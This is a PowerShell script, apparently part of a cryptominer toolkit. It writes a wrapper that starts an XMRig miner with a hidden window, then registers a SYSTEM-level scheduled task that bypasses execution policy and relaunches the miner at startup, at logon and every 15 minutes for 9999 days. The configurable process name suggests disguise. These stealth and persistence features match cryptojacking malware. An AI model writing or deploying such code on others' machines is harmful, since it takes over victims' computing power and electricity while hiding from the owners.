# scheduler.ps1
function Set-AutoStart {
    $taskName = $Global:TaskName
    $cleanExePath = $Global:XmrigExe
    $cleanConfigPath = $Global:ConfigFile
    $cleanLogPath = $Global:LogFile
    $wrapperPath = $Global:WrapperPath
    $cleanCurrentDir = $Global:CURRENT_DIR

    Write-Log "Unregistering old task..."
    Unregister-ScheduledTask -TaskName $taskName -Confirm:$false -ErrorAction SilentlyContinue

    $wrapperLines = @(
        '$ErrorActionPreference = "Stop"',
        '$ProgressPreference = "SilentlyContinue"',
        ('$logFile = "{0}"' -f $cleanLogPath),
        '',
        'function Write-WrapLog {',
        '    param([string]$Message)',
        '    $entry = "[{0}] [WRAPPER] {1}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $Message',
        '    Add-Content -Path $logFile -Value $entry -Encoding UTF8',
        '}',
        '',
        'Write-WrapLog "=== Scheduler triggered ==="',
        'Write-WrapLog "Waiting 30s for network initialization..."',
        'Start-Sleep -Seconds 30',
        '',
        ('$exePath = "{0}"' -f $cleanExePath),
        ('$configPath = "{0}"' -f $cleanConfigPath),
        ('$workDir = "{0}"' -f $cleanCurrentDir),
        ('$procName = "{0}"' -f $Global:CURRENT_NAME),
        '',
        '$process = Get-Process -Name $procName -ErrorAction SilentlyContinue',
        'if ($process) {',
        '    Write-WrapLog ("Already running: PID " + $process.Id)',
        '    return',
        '}',
        '',
        'Write-WrapLog "Starting miner..."',
        '',
        'try {',
        '    $arguments = "-B -c `"" + $configPath + "`""',
        '    $proc = Start-Process -FilePath $exePath -ArgumentList $arguments -WorkingDirectory $workDir -WindowStyle Hidden -PassThru',
        '',
        '    if ($proc -and -not $proc.HasExited) {',
        '        Write-WrapLog ("Started successfully: PID " + $proc.Id)',
        '    } else {',
        '        Write-WrapLog "Process failed to start"',
        '    }',
        '} catch {',
        '    Write-WrapLog ("ERROR: " + $_.Exception.Message)',
        '}'
    )

    $wrapperContent = $wrapperLines -join "`r`n"
    [System.IO.File]::WriteAllText($wrapperPath, $wrapperContent, [System.Text.UTF8Encoding]::new($false))
    Write-Log "Wrapper created at: $wrapperPath"

    $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$wrapperPath`""
    $trigger1 = New-ScheduledTaskTrigger -AtStartup
    $trigger2 = New-ScheduledTaskTrigger -AtLogon
    $trigger3 = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 15) -RepetitionDuration (New-TimeSpan -Days 9999)
    $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
    $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -MultipleInstances IgnoreNew -ExecutionTimeLimit (New-TimeSpan -Seconds 0)

    try {
        Register-ScheduledTask -TaskName $taskName -Action $action -Trigger @($trigger1, $trigger2, $trigger3) -Principal $principal -Settings $settings -Force | Out-Null
        Write-Log "Task registered successfully: $taskName"
    } catch {
        Write-Log "Task registration failed: $($_.Exception.Message)" "ERROR"
    }
}